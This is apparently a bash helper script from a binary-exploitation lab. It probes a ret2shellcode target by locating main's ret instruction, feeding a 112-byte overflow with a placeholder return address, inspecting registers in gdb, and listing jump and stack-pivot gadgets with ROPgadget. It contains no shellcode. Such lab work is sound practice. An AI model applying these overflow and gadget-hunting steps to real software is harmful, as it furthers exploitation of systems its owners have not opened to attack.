#!/usr/bin/env bash
set -uo pipefail
BIN=/root/lab2/targets/ex2a/ret2shellcode
W=/root/lab2/work/ret2shellcode
cd "$W"

RET_ADDR=$(objdump -d -M intel "$BIN" | sed -n '/<main>:/,/^$/p' | grep -E '\sret\s*$' | head -1 | awk '{print $1}' | tr -d ':')
echo "main 的 ret 指令地址: 0x$RET_ADDR"

/usr/bin/python3 - <<PY > /tmp/r2s_in.txt
import sys
sys.stdout.buffer.write(b"A"*112 + b"\xef\xbe\xad\xde" + b"\n")
PY

TERM=xterm gdb -q -batch \
  -ex 'set pagination off' \
  -ex "file $BIN" \
  -ex "break *0x$RET_ADDR" \
  -ex 'run < /tmp/r2s_in.txt' \
  -ex 'info registers eax ebx ecx edx esi edi ebp esp eip' \
  -ex 'printf "buf 应在 esp 附近: esp=%#x\n", $esp' \
  -ex 'x/4wx $esp' \
  2>&1 | grep -vE "curses|Terminal features|Error disabling|libthread_db|Using host"

echo
echo "=== 可用的 jmp/call reg gadget ==="
export TERM=xterm
ROPgadget --binary "$BIN" 2>/dev/null | grep -E ":\s(jmp|call) (eax|ebx|ecx|edx|esi|edi|esp)\s*;" | head -20
echo "--- xchg / mov esp ---"
ROPgadget --binary "$BIN" 2>/dev/null | grep -E "xchg (eax|ebx|ecx|edx), esp|mov esp," | head -10
